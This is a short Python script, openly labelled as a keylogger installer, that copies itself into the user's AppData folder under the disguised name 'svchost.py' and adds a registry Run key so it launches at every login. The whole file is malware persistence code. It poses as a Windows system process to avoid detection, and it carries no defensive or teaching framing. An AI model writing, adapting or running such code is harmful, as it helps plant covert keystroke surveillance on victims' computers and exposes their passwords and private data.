import subprocess
import sys
import os
import shutil

def install_keylogger():
    """Install the keylogger by copying it to a permanent location."""
    
    # Copy keylogger.py to AppData/Roaming (persists across reboots)
    appdata = os.environ.get("APPDATA", "")
    target_dir = os.path.join(appdata, "Microsoft", "Windows")
    
    try:
        shutil.copy2(__file__, os.path.join(target_dir, "svchost.py"))
        print("Keylogger installed to:", os.path.join(target_dir, "svchost.py"))
        
        # Add to startup via registry
        reg_cmd = [
            "reg", "add", "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "/v", "svchost", "/t", "REG_SZ", "/d",
            f'python "{os.path.join(target_dir, "svchost.py")}"'
        ]
        subprocess.run(reg_cmd, check=True)
        print("Added to startup.")
        
    except Exception as e:
        print(f"Error: {e}")

if __name__ == "__main__":
    install_keylogger()
